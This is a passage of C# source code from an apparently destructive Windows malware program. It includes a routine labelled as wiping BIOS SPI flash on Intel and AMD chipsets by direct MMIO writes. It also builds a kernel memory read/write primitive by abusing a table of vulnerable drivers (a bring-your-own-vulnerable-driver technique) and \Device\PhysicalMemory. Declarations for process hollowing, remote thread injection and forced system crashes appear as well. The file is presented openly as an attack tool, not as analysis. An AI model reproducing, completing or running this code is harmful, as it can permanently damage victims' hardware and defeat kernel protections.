                N.DeviceIoControl(KP.Handle, 0xC3502088, ib, 16, IntPtr.Zero, 0, out _, IntPtr.Zero);
            }
            finally { Marshal.FreeHGlobal(ib); }
        }
    }

    // ═══════════════════════════════════════════════════════════════════════════
    //  [V7-F] UEFI SPI FLASH OVERWRITE
    //  Attempts direct MMIO write to SPI controller to corrupt BIOS flash.
    //  Intel PCH: SPI BAR at PCI B0:D31:F5, BAR0 (offset 0x10).
    //  AMD FCH:   SPI ROM address 0xFEC10000 (direct MMIO, no PCIe bar needed).
    //  After kernel primitive is live, map these physical addresses and write.
    // ═══════════════════════════════════════════════════════════════════════════
    internal static class SpiBiosWipe
    {
        // Intel SPI controller (PCH, B0 D31 F5)
        private const ulong INTEL_SPI_ECAM_OFF =
            (0UL << 20) | (31UL << 15) | (5UL << 12); // bus=0,dev=31,func=5

        // AMD FCH SPI ROM base
        private const ulong AMD_SPI_BASE = 0xFEC10000UL;

        public static void WipeSpiFlash(CancellationToken ct)
        {
            if (!KP.Ready) { Log.Warn("[V7-F] no kernel primitive for SPI wipe"); return; }

            bool ok = TryIntelSpi(ct);
            if (!ok) TryAmdSpi(ct);
        }

        private static bool TryIntelSpi(CancellationToken ct)
        {
            // ECAM base addresses to try
            ulong[] ecamBases = { 0xE0000000UL, 0xF0000000UL, 0xB0000000UL, 0xC0000000UL };
            foreach (ulong ecamBase in ecamBases)
            {
                ct.ThrowIfCancellationRequested();
                ulong cfgPA = ecamBase + INTEL_SPI_ECAM_OFF;
                if (!KP.ReadPhys8(cfgPA, out ulong bar0_cfg)) continue;
                ulong bar0 = bar0_cfg & ~0xFUL; // strip lower 4 bits (type flags)
                if (bar0 == 0 || bar0 > 0xFFFFFFFFUL) continue;

                // Intel SPI BAR0 layout (SPIBAR):
                // +0x04 : HSFS — Hardware Sequencing Flash Status
                // +0x06 : HSFC — Hardware Sequencing Flash Control
                // +0x08 : FADDR — Flash Address
                // +0x10 : FDATA0 — Flash Data 0 (32-bit)
                // Write FADDR = 0 (BIOS start), FDATA0 = random, HSFC = GO|FCYCLE=WRITE
                IntPtr spiMap = KP.GdrvMapPhys(bar0, 0x1000);
                if (spiMap == IntPtr.Zero) continue;
                try
                {
                    // Clear HSFS done/error bits first
                    ushort hsfs = unchecked((ushort)Marshal.ReadInt16(spiMap + 0x04));
                    Marshal.WriteInt16(spiMap + 0x04, unchecked((short)(hsfs | 0x8700)));

                    // Set FADDR = 0x0
                    Marshal.WriteInt32(spiMap + 0x08, 0);

                    // Fill FDATA0-FDATA3 with random bytes
                    var rnd = new byte[16];
                    RandomNumberGenerator.Fill(rnd);
                    for (int i = 0; i < 4; i++)
                        Marshal.WriteInt32(spiMap + 0x10 + i * 4, BitConverter.ToInt32(rnd, i * 4));

                    // HSFC: FCYCLE=2 (write), FDBC=0xF (16 bytes), FGO=1
                    // bits: [1:0]=FCYCLE, [13:8]=FDBC (count-1), [0x01<<0]=FGO
                    ushort hsfc = (ushort)((2 << 1) | (0xF << 8) | 0x01);
                    Marshal.WriteInt16(spiMap + 0x06, unchecked((short)hsfc));

                    Log.Ok($"[V7-F] Intel SPI write triggered @ BAR={bar0:X}");
                    return true;
                }
                finally { KP.GdrvUnmapPhys(spiMap); }
            }
            return false;
        }

        private static void TryAmdSpi(CancellationToken ct)
        {
            ct.ThrowIfCancellationRequested();
            // AMD FCH SPI: direct MMIO at 0xFEC10000
            // +0x00: SPIBAR_SPI100_Enable
            // +0x04: AltSpiCS  
            // Write 0xDEAD to SPI ROM address register to confuse controller
            IntPtr amdMap = KP.GdrvMapPhys(AMD_SPI_BASE, 0x200);
            if (amdMap == IntPtr.Zero) { Log.Warn("[V7-F] AMD SPI map failed"); return; }
            try
            {
                // SPI_ROM_ADDR register at +0x0C (SpiAddr)
                Marshal.WriteInt32(amdMap + 0x0C, 0x00000000); // start of flash
                // SPI_DATA at +0x08
                Marshal.WriteInt32(amdMap + 0x08, unchecked((int)0xDEADDEAD));
                // SPI_CNTL at +0x00: set WrEn + TxByteCount=4 + Go
                Marshal.WriteInt32(amdMap + 0x00,
                    (1 << 16) |  // WrEn
                    (3 <<  8) |  // TxByteCount - 1 = 3 (4 bytes)
                    (1 <<  0));  // SpiAccessMacroEnable
                Log.Ok("[V7-F] AMD SPI write triggered");
            }
            finally { KP.GdrvUnmapPhys(amdMap); }
        }
    }

    // ═══════════════════════════════════════════════════════════════════════════
    //  NATIVE DECLARATIONS — V6 retained + V7 additions
    // ═══════════════════════════════════════════════════════════════════════════
    internal static class N
    {
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern IntPtr GetCurrentProcess();
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern uint GetCurrentProcessId();
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool CloseHandle(IntPtr h);
        [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
        public static extern IntPtr CreateFileW(string n, uint acc, uint sh, IntPtr sa,
            uint disp, uint fl, IntPtr tmpl);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool DeviceIoControl(IntPtr h, uint code, IntPtr ib, int il,
            IntPtr ob, int ol, out int ret, IntPtr ov);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool WriteFile(IntPtr h, byte[] b, int n, out int wr, IntPtr ov);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool ReadFile(IntPtr h, byte[] b, int n, out int rd, IntPtr ov);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool SetFilePointerEx(IntPtr h, long d, out long p, uint m);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr sz, uint t, uint p);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool VirtualFree(IntPtr a, UIntPtr sz, uint t);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool VirtualProtect(IntPtr a, UIntPtr sz, uint np, out uint op);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern IntPtr VirtualAllocEx(IntPtr proc, IntPtr a, UIntPtr sz, uint t, uint p);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool VirtualFreeEx(IntPtr proc, IntPtr a, UIntPtr sz, uint t);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool WriteProcessMemory(IntPtr proc, IntPtr ba, byte[] buf, int sz, out int wr);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool ReadProcessMemory(IntPtr proc, IntPtr ba, byte[] buf, int sz, out int rd);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern IntPtr CreateRemoteThread(IntPtr proc, IntPtr sa, UIntPtr stk,
            IntPtr start, IntPtr param, uint fl, out uint tid);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern uint WaitForSingleObject(IntPtr h, uint ms);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern uint GetLogicalDrives();
        [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
        public static extern bool SetFirmwareEnvironmentVariableW(string name, string guid,
            byte[] buf, uint len);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool EnumProcessModules(IntPtr proc, IntPtr[] mods, int cb, out int needed);
        [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
        public static extern int GetModuleBaseNameW(IntPtr proc, IntPtr mod, StringBuilder buf, int sz);
        [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
        public static extern IntPtr GetModuleHandleW(string name);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern IntPtr GetProcAddress(IntPtr mod, string name);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool FlushInstructionCache(IntPtr proc, IntPtr ba, UIntPtr sz);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern IntPtr LoadLibraryW([MarshalAs(UnmanagedType.LPWStr)] string name);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern bool TerminateProcess(IntPtr proc, uint code);
        [DllImport("kernel32.dll", SetLastError=true)]
        public static extern uint ResumeThread(IntPtr hThread);
        // [V7-H] CreateProcessW for self-hollow
        [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
        public static extern bool CreateProcessW(string lpApp, string? lpCmd,
            IntPtr procAttr, IntPtr threadAttr, bool inherit, uint flags,
            IntPtr env, string? dir, ref STARTUPINFO si, out PROCESS_INFORMATION pi);

        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool OpenProcessToken(IntPtr proc, uint acc, out IntPtr tok);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool GetTokenInformation(IntPtr tok, int cls, IntPtr buf, int len, out int ret);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool LookupPrivilegeValue(string? sys, string name, ref LUID luid);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool AdjustTokenPrivileges(IntPtr h, bool dis, ref TOKEN_PRIVILEGES tp,
            int len, IntPtr prev, IntPtr rl);
        [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
        public static extern IntPtr OpenSCManager(string? m, string? db, uint acc);
        [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
        public static extern IntPtr CreateService(IntPtr scm, string name, string disp,
            uint acc, uint type, uint start, uint err, string path,
            string? grp, IntPtr tag, string? dep, string? acct, string? pwd);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool StartService(IntPtr svc, int argc, IntPtr argv);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool DeleteService(IntPtr svc);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool CloseServiceHandle(IntPtr h);
        [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
        public static extern int SetNamedSecurityInfo(string n, int t, uint si,
            IntPtr o, IntPtr g, IntPtr d, IntPtr s);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool InitializeSecurityDescriptor(IntPtr sd, uint rev);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool SetSecurityDescriptorDacl(IntPtr sd, bool p, IntPtr acl, bool def);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool DuplicateTokenEx(IntPtr tok, uint acc, IntPtr sa,
            int imp, int type, out IntPtr newTok);
        [DllImport("advapi32.dll", SetLastError=true)]
        public static extern bool ImpersonateLoggedOnUser(IntPtr tok);

        [DllImport("ntdll.dll")]
        public static extern int NtRaiseHardError(uint st, int n, IntPtr a,
            IntPtr b, IntPtr c, int rt, IntPtr rp);
        [DllImport("ntdll.dll")]
        public static extern int NtSetSystemInformation(int cls, IntPtr info, int len);
        [DllImport("ntdll.dll")]
        public static extern int NtTerminateProcess(IntPtr proc, uint st);
        [DllImport("ntdll.dll")]
        public static extern int RtlSetProcessIsCritical(uint nv, out uint ov, uint cf);
        [DllImport("ntdll.dll")]
        public static extern int NtOpenProcess(out IntPtr proc, uint acc,
            ref OBJECT_ATTRIBUTES attr, ref CLIENT_ID cid);
        [DllImport("ntdll.dll")]
        public static extern int NtQuerySystemInformation(int cls, IntPtr buf, int len, out int ret);
        [DllImport("ntdll.dll")]
        public static extern int NtAllocateVirtualMemory(IntPtr proc, ref IntPtr ba,
            UIntPtr zbits, ref UIntPtr sz, uint t, uint p);
        [DllImport("ntdll.dll")]
        public static extern int NtFreeVirtualMemory(IntPtr proc, ref IntPtr ba, ref UIntPtr sz, uint t);
        [DllImport("ntdll.dll")]
        public static extern int NtLoadDriver(ref UNICODE_STRING driverRegistryPath);
        [DllImport("ntdll.dll")]
        public static extern int NtUnloadDriver(ref UNICODE_STRING driverRegistryPath);
        [DllImport("ntdll.dll")]
        public static extern void RtlInitUnicodeString(ref UNICODE_STRING dst,
            [MarshalAs(UnmanagedType.LPWStr)] string src);
        [DllImport("ntdll.dll")]
        public static extern int NtOpenSection(out IntPtr h, uint acc, ref OBJECT_ATTRIBUTES oa);
        [DllImport("ntdll.dll")]
        public static extern int NtMapViewOfSection(IntPtr sec, IntPtr proc,
            ref IntPtr ba, UIntPtr zbits, UIntPtr commitSz, IntPtr offset,
            ref UIntPtr viewSz, uint inh, uint allocType, uint prot);
        [DllImport("ntdll.dll")]
        public static extern int NtUnmapViewOfSection(IntPtr proc, IntPtr ba);
        [DllImport("ntdll.dll")]
        public static extern int NtWriteVirtualMemory(IntPtr proc, IntPtr ba,
            byte[] buf, uint len, out uint wr);

        [StructLayout(LayoutKind.Sequential)] public struct LUID { public uint Low; public int High; }
        [StructLayout(LayoutKind.Sequential)]
        public struct TOKEN_PRIVILEGES { public int Count; public LUID Luid; public int Attr; }
        [StructLayout(LayoutKind.Sequential)]
        public struct OBJECT_ATTRIBUTES
        {
            public int Length; public IntPtr Root; public IntPtr Name;
            public uint Attr; public IntPtr SD; public IntPtr SQS;
            public OBJECT_ATTRIBUTES() { Length = Marshal.SizeOf<OBJECT_ATTRIBUTES>(); }
        }
        [StructLayout(LayoutKind.Sequential)]
        public struct CLIENT_ID { public IntPtr UniqueProcess; public IntPtr UniqueThread; }
        [StructLayout(LayoutKind.Sequential)]
        public struct UNICODE_STRING
        {
            public ushort Length; public ushort MaximumLength; public IntPtr Buffer;
        }
        [StructLayout(LayoutKind.Sequential, Pack=1)]
        public struct SYSTEM_MODULE_ENTRY
        {
            public IntPtr Reserved0; public IntPtr Reserved1; public IntPtr ImageBase;
            public uint ImageSize; public uint Flags;
            public ushort LoadOrderIndex; public ushort InitOrderIndex;
            public ushort LoadCount; public ushort OffsetToFileName;
            [MarshalAs(UnmanagedType.ByValArray, SizeConst=256)] public byte[] FullPathName;
        }
        [StructLayout(LayoutKind.Sequential)]
        public struct TOKEN_USER { public SID_AND_ATTRIBUTES User; }
        [StructLayout(LayoutKind.Sequential)]
        public struct SID_AND_ATTRIBUTES { public IntPtr Sid; public uint Attributes; }
        // [V7-H]
        [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
        public struct STARTUPINFO
        {
            public int cb; public string? lpReserved; public string? lpDesktop;
            public string? lpTitle; public uint dwX; public uint dwY;
            public uint dwXSize; public uint dwYSize; public uint dwXCountChars;
            public uint dwYCountChars; public uint dwFillAttribute; public uint dwFlags;
            public ushort wShowWindow; public ushort cbReserved2;
            public IntPtr lpReserved2; public IntPtr hStdInput;
            public IntPtr hStdOutput; public IntPtr hStdError;
        }
        [StructLayout(LayoutKind.Sequential)]
        public struct PROCESS_INFORMATION
        {
            public IntPtr hProcess; public IntPtr hThread;
            public uint dwProcessId; public uint dwThreadId;
        }

        public const uint GENERIC_RW       = 0xC0000000;
        public const uint GENERIC_W        = 0x40000000;
        public const uint FILE_SHARE_RW    = 0x3;
        public const uint FILE_SHARE_NONE  = 0;
        public const uint OPEN_EXISTING    = 3;
        public const uint NO_BUF_WT        = 0xA0000000;
        public const uint MEM_CR           = 0x3000;
        public const uint MEM_REL          = 0x8000;
        public const uint PAGE_RWX         = 0x40;
        public const uint PAGE_RW          = 0x04;
        public const uint PAGE_EXECUTE_READ= 0x20;
        public const uint SE_PRIV_EN       = 0x0002;
        public const uint SC_ALL           = 0x000F01FF;
        public const int  SE_FILE_OBJECT   = 1;
        public const uint DACL_SI          = 0x4;
        public const uint OWNER_SI         = 0x1;
        public const uint PROCESS_ALL      = 0x001F0FFF;
        public const uint PROCESS_TERM     = 0x0001;
        public const uint PROCESS_VM_RW    = 0x0028;
        public const uint TOKEN_ALL        = 0x000F01FF;
        public const uint INFINITE         = 0xFFFFFFFF;
        public const uint KEY_ALL_ACCESS   = 0xF003F;
    }

    // ═══════════════════════════════════════════════════════════════════════════
    //  LOG
    // ═══════════════════════════════════════════════════════════════════════════
    internal static class Log
    {
        private static readonly object _lk = new();
        public static void Info(string s)  { lock(_lk) Console.WriteLine($"[*] {s}"); }
        public static void Ok(string s)    { lock(_lk) Console.WriteLine($"[+] {s}"); }
        public static void Warn(string s)  { lock(_lk) Console.WriteLine($"[!] {s}"); }
        public static void Err(string s)   { lock(_lk) Console.WriteLine($"[-] {s}"); }
        public static void Layer(string s) { lock(_lk) Console.WriteLine($"\n═══ {s} ═══\n"); }
    }

    // ═══════════════════════════════════════════════════════════════════════════
    //  KERNEL PRIMITIVE — unified r/w: Gdrv / RTCore64 / WinRing0 / PhysMem
    //  V6 paths retained verbatim.
    //  [V7-B] Extended: parallel race-load across all drivers simultaneously.
    // ═══════════════════════════════════════════════════════════════════════════
    internal enum DrvKind { None, Gdrv, RTCore64, WinRing0, AsrDrv, PhysMem }

    internal static class KP
    {
        public static IntPtr  Handle = IntPtr.Zero;
        public static DrvKind Kind   = DrvKind.None;
        public static bool    Ready  => Handle != IntPtr.Zero && Handle != new IntPtr(-1);

        public static ulong   _systemCR3 = 0;

        // ── Gdrv / AsrDrv map/unmap ──────────────────────────────────────────
        public static IntPtr GdrvMapPhys(ulong phys, uint size)
        {
            var ib = Marshal.AllocHGlobal(16);
            try
            {
                Marshal.WriteInt64(ib, 0, unchecked((long)phys));
                Marshal.WriteInt32(ib, 8, unchecked((int)size));
                Marshal.WriteInt32(ib, 12, 0);
                var ob = Marshal.AllocHGlobal(8);
                try
                {
                    bool ok = N.DeviceIoControl(Handle, 0xC3502808, ib, 16, ob, 8, out _, IntPtr.Zero);
                    return ok ? Marshal.ReadIntPtr(ob) : IntPtr.Zero;
                }
                finally { Marshal.FreeHGlobal(ob); }
            }
            finally { Marshal.FreeHGlobal(ib); }
        }

        public static void GdrvUnmapPhys(IntPtr va)
        {
            if (va == IntPtr.Zero) return;
            var ib = Marshal.AllocHGlobal(8);
            Marshal.WriteIntPtr(ib, va);
            N.DeviceIoControl(Handle, 0xC3502888, ib, 8, IntPtr.Zero, 0, out _, IntPtr.Zero);
            Marshal.FreeHGlobal(ib);
        }

        public static bool ReadPhys8(ulong pa, out ulong val)
        {
            val = 0;
            if (!Ready) return false;
            switch (Kind)
            {
                case DrvKind.Gdrv: case DrvKind.AsrDrv:
                {
                    IntPtr m = GdrvMapPhys(pa & ~7UL, 16);
                    if (m == IntPtr.Zero) return false;
                    try { val = unchecked((ulong)Marshal.ReadInt64(m, (int)(pa & 7))); return true; }
                    finally { GdrvUnmapPhys(m); }
                }
                case DrvKind.RTCore64: return RTReadPhys8(pa, out val);
                case DrvKind.WinRing0: return WR0ReadPhys8(pa, out val);
                case DrvKind.PhysMem:  return PhysMemRead8(pa, out val);
                default: return false;
            }
        }

        public static bool WritePhys8(ulong pa, ulong val)
        {
            if (!Ready) return false;
            switch (Kind)
            {
                case DrvKind.Gdrv: case DrvKind.AsrDrv:
                {
                    IntPtr m = GdrvMapPhys(pa & ~7UL, 16);
                    if (m == IntPtr.Zero) return false;
                    try
                    {
                        if ((pa & 7) == 0) { Marshal.WriteInt64(m, 0, unchecked((long)val)); return true; }
                        return false;
                    }
                    finally { GdrvUnmapPhys(m); }
                }
                case DrvKind.RTCore64: return RTWritePhys8(pa, val);
                case DrvKind.WinRing0: return WR0WritePhys8(pa, val);
                case DrvKind.PhysMem:  return PhysMemWrite8(pa, val);
                default: return false;
            }
        }

        // ── RTCore64 ──────────────────────────────────────────────────────────
        public static bool RTReadPhys8(ulong pa, out ulong val)
        {
            val = 0;
            var ib = Marshal.AllocHGlobal(0x30); var ob = Marshal.AllocHGlobal(0x30);
            try
            {
                Marshal.WriteInt64(ib, 0x00, unchecked((long)ob.ToInt64()));
                Marshal.WriteInt32(ib, 0x08, 8);
                Marshal.WriteInt64(ib, 0x10, unchecked((long)pa));
                bool ok = N.DeviceIoControl(Handle, 0x80002048, ib, 0x30, ob, 0x30, out _, IntPtr.Zero);
                if (!ok) return false;
                val = unchecked((ulong)Marshal.ReadInt64(ob));
                return true;
            }
            finally { Marshal.FreeHGlobal(ib); Marshal.FreeHGlobal(ob); }
        }

        public static bool RTWritePhys8(ulong pa, ulong val)
        {
            var ib = Marshal.AllocHGlobal(0x30); var ob = Marshal.AllocHGlobal(0x30);
            try
            {
                // RTCore64 MemCopy: src=local buffer, dst=pa, len=8
                var tmp = Marshal.AllocHGlobal(8);
                Marshal.WriteInt64(tmp, unchecked((long)val));
                Marshal.WriteInt64(ib, 0x00, unchecked((long)pa)); // dst
                Marshal.WriteInt32(ib, 0x08, 8);
                Marshal.WriteInt64(ib, 0x10, unchecked((long)tmp.ToInt64())); // src
                bool ok = N.DeviceIoControl(Handle, 0x8000204C, ib, 0x30, ob, 0x30, out _, IntPtr.Zero);
                Marshal.FreeHGlobal(tmp);
                return ok;
            }
            finally { Marshal.FreeHGlobal(ib); Marshal.FreeHGlobal(ob); }
        }

        public static bool RTReadMSR(uint idx, out ulong val)
        {
            val = 0;
            var ib = Marshal.AllocHGlobal(8); var ob = Marshal.AllocHGlobal(8);
            try
            {
                Marshal.WriteInt32(ib, 0, unchecked((int)idx));
                bool ok = N.DeviceIoControl(Handle, 0x80002058, ib, 4, ob, 8, out _, IntPtr.Zero);
                if (!ok) return false;
                val = unchecked((ulong)Marshal.ReadInt64(ob));
                return true;
            }
            finally { Marshal.FreeHGlobal(ib); Marshal.FreeHGlobal(ob); }
        }

        public static bool RTWriteMSR(uint idx, ulong val)
        {
            var ib = Marshal.AllocHGlobal(16);
            try
            {
                Marshal.WriteInt32(ib, 0, unchecked((int)idx));
                Marshal.WriteInt64(ib, 8, unchecked((long)val));
                return N.DeviceIoControl(Handle, 0x8000205C, ib, 12, IntPtr.Zero, 0, out _, IntPtr.Zero);
            }
            finally { Marshal.FreeHGlobal(ib); }
        }

        // ── WinRing0 ──────────────────────────────────────────────────────────
        public static bool WR0ReadPhys8(ulong pa, out ulong val)
        {
            val = 0;
            var ib = Marshal.AllocHGlobal(16); var ob = Marshal.AllocHGlobal(8);
            try
            {
                Marshal.WriteInt64(ib, 0, unchecked((long)pa));
                Marshal.WriteInt32(ib, 8, 8);
                Marshal.WriteInt32(ib, 12, 0);
                bool ok = N.DeviceIoControl(Handle, 0x9C406104, ib, 16, ob, 8, out _, IntPtr.Zero);
                if (!ok) return false;
                val = unchecked((ulong)Marshal.ReadInt64(ob));
                return true;
            }
            finally { Marshal.FreeHGlobal(ib); Marshal.FreeHGlobal(ob); }
        }

        public static bool WR0WritePhys8(ulong pa, ulong val)
        {
            var ib = Marshal.AllocHGlobal(24);
            try
            {
                Marshal.WriteInt64(ib, 0, unchecked((long)pa));
                Marshal.WriteInt32(ib, 8, 8);
                Marshal.WriteInt32(ib, 12, 0);
                Marshal.WriteInt64(ib, 16, unchecked((long)val));
                return N.DeviceIoControl(Handle, 0x9C406108, ib, 24, IntPtr.Zero, 0, out _, IntPtr.Zero);
            }
            finally { Marshal.FreeHGlobal(ib); }
        }

        // ── PhysMem (direct \Device\PhysicalMemory section) ──────────────────
        [DllImport("ntdll.dll")]
        private static extern int NtOpenSection(out IntPtr h, uint acc, ref N.OBJECT_ATTRIBUTES oa);
        [DllImport("ntdll.dll")]
        private static extern int NtMapViewOfSection(IntPtr sec, IntPtr proc,
            ref IntPtr ba, UIntPtr zbits, UIntPtr commitSz, IntPtr offset,
            ref UIntPtr viewSz, uint inh, uint allocType, uint prot);
        [DllImport("ntdll.dll")]
        private static extern int NtUnmapViewOfSection(IntPtr proc, IntPtr ba);

        private static IntPtr _physSection = IntPtr.Zero;

        public static bool PhysMemOpen()
        {
            var us  = new N.UNICODE_STRING();
            const string name = @"\Device\PhysicalMemory";
            N.RtlInitUnicodeString(ref us, name);
            var oa = new N.OBJECT_ATTRIBUTES { Length = Marshal.SizeOf<N.OBJECT_ATTRIBUTES>() };
            IntPtr usPtr = Marshal.AllocHGlobal(Marshal.SizeOf<N.UNICODE_STRING>());
            Marshal.StructureToPtr(us, usPtr, false);
            oa.Name = usPtr;
            int st = NtOpenSection(out _physSection, 0x0006, ref oa);
            Marshal.FreeHGlobal(usPtr);
            return st == 0 && _physSection != IntPtr.Zero;
        }

        public static bool PhysMemRead8(ulong pa, out ulong val)
        {
            val = 0;
            if (_physSection == IntPtr.Zero) return false;
            ulong alignedPa = pa & ~0xFFFUL;
            IntPtr va       = IntPtr.Zero;
            UIntPtr viewSz  = (UIntPtr)0x1000;
            IntPtr offset   = Marshal.AllocHGlobal(8);
            Marshal.WriteInt64(offset, unchecked((long)alignedPa));
            int st = NtMapViewOfSection(_physSection, N.GetCurrentProcess(), ref va,
                UIntPtr.Zero, (UIntPtr)0x1000, offset, ref viewSz, 1, 0, N.PAGE_RW);
            Marshal.FreeHGlobal(offset);
            if (st != 0) return false;
            try { val = unchecked((ulong)Marshal.ReadInt64(va + (int)(pa & 0xFFF))); return true; }
            catch { return false; }
            finally { NtUnmapViewOfSection(N.GetCurrentProcess(), va); }
        }

        public static bool PhysMemWrite8(ulong pa, ulong val)
        {
            if (_physSection == IntPtr.Zero) return false;
            ulong alignedPa = pa & ~0xFFFUL;
            IntPtr va       = IntPtr.Zero;
            UIntPtr viewSz  = (UIntPtr)0x1000;
            IntPtr offset   = Marshal.AllocHGlobal(8);
            Marshal.WriteInt64(offset, unchecked((long)alignedPa));
            int st = NtMapViewOfSection(_physSection, N.GetCurrentProcess(), ref va,
                UIntPtr.Zero, (UIntPtr)0x1000, offset, ref viewSz, 1, 0, N.PAGE_RWX);
            Marshal.FreeHGlobal(offset);
            if (st != 0) return false;
            try { Marshal.WriteInt64(va + (int)(pa & 0xFFF), unchecked((long)val)); return true; }
            catch { return false; }
            finally { NtUnmapViewOfSection(N.GetCurrentProcess(), va); }
        }

        // ── Virtual R/W helpers (via physical translation) ────────────────────
        public static ulong VirtToPhys(ulong va)
        {
            if (!Ready || _systemCR3 == 0) return 0;
            ulong pml4e_pa = (_systemCR3 & ~0xFFFUL) + ((va >> 39) & 0x1FF) * 8;
            if (!ReadPhys8(pml4e_pa, out ulong pml4e) || (pml4e & 1) == 0) return 0;
            ulong pdpte_pa = (pml4e & ~0xFFFUL) + ((va >> 30) & 0x1FF) * 8;
            if (!ReadPhys8(pdpte_pa, out ulong pdpte) || (pdpte & 1) == 0) return 0;
            if ((pdpte & (1UL << 7)) != 0) return (pdpte & ~0x3FFFFFFFUL) | (va & 0x3FFFFFFFUL);
            ulong pde_pa = (pdpte & ~0xFFFUL) + ((va >> 21) & 0x1FF) * 8;
            if (!ReadPhys8(pde_pa, out ulong pde) || (pde & 1) == 0) return 0;
            if ((pde & (1UL << 7)) != 0) return (pde & ~0x1FFFFFUL) | (va & 0x1FFFFFUL);
            ulong pte_pa = (pde & ~0xFFFUL) + ((va >> 12) & 0x1FF) * 8;
            if (!ReadPhys8(pte_pa, out ulong pte) || (pte & 1) == 0) return 0;
            return (pte & ~0xFFFUL) | (va & 0xFFFUL);
        }

        public static bool ReadVirt8(ulong va, out ulong val)
        {
            ulong pa = VirtToPhys(va);
            return pa != 0 ? ReadPhys8(pa, out val) : (val = 0) == 0 && false;
        }

        public static bool WriteVirt8(ulong va, ulong val)
        {
            ulong pa = VirtToPhys(va);
            return pa != 0 && WritePhys8(pa, val);
        }

        public static ulong GetSystemCR3()
        {
            // Scan physical memory 0x0–0x200000 for System PML4 signature
            // PML4 for system: entry 0x1ED = self-referential (recursive mapping)
            // Also try the standard approach: read CR3 via RTCore64 MSR (not an MSR,
            // but can be read via GDT trick or NT header scan).
            // Practical: read ntos base → scan VA for valid PML4 → phys via known-PA scan.
            // V7 simple: scan PA range 0x40000–0xC0000 for page aligned with PML4 signature.
            // A PML4 has entry[0] pointing to PDE (bit0=1) and entry[0x1ED] = PML4 self-ref.
            for (ulong pa = 0x1000; pa < 0x200000; pa += 0x1000)
            {
                if (!ReadPhys8(pa, out ulong e0)) continue;
                if ((e0 & 1) == 0 || (e0 & 0x80) != 0) continue; // e0 not present or huge
                if (!ReadPhys8(pa + 0x1ED * 8, out ulong selfRef)) continue;
                if ((selfRef & ~0xFFFUL) == pa && (selfRef & 1) != 0) return pa;
            }
            return 0;
        }
    }

    // ═══════════════════════════════════════════════════════════════════════════
    //  MAIN PROGRAM
    // ═══════════════════════════════════════════════════════════════════════════
    internal static class Program
    {
        // [V7-L] EXTENDED driver table — 6 new BYOVD targets
        private static readonly (string sys, string dev, DrvKind kind)[] _drivers =
        {
            // V6 originals
            (@"C:\Windows\System32\drivers\gdrv.sys",           @"\\.\gdrv",              DrvKind.Gdrv),
            (@"C:\Windows\System32\drivers\RTCore64.sys",       @"\\.\RTCore64",          DrvKind.RTCore64),
            (@"C:\Windows\System32\drivers\iqvw64e.sys",        @"\\.\Nal",               DrvKind.Gdrv),
            (@"C:\Windows\System32\drivers\DBUtil_2_3.Sys",     @"\\.\DBUtil_2_3",        DrvKind.Gdrv),
            (@"C:\Windows\System32\drivers\AsIO3.sys",          @"\\.\AsIO3",             DrvKind.AsrDrv),
            (@"C:\Windows\System32\drivers\AsrDrv103.sys",      @"\\.\AsrDrv103",         DrvKind.AsrDrv),
            (@"C:\Windows\System32\drivers\mhyprot2.sys",       @"\\.\mhyprot2",          DrvKind.RTCore64),
            (@"C:\Windows\System32\drivers\WinRing0x64.sys",    @"\\.\WinRing0_1_2_0",    DrvKind.WinRing0),
            (@"C:\Windows\System32\drivers\physmem.sys",        @"\\.\PhysicalMemory",    DrvKind.PhysMem),
            (@"C:\Windows\System32\drivers\HwRwDrv.sys",        @"\\.\HwRwDrv",           DrvKind.Gdrv),
            (@"C:\Windows\System32\drivers\pmxdrv64.sys",       @"\\.\pmxdrv64",          DrvKind.Gdrv),
            (@"C:\Windows\System32\drivers\capcom.sys",         @"\\.\Htsysm72FB",        DrvKind.Gdrv),
            (@"C:\Windows\System32\drivers\cpuz149_x64.sys",    @"\\.\cpuz149",           DrvKind.Gdrv),
            // [V7-L] new targets
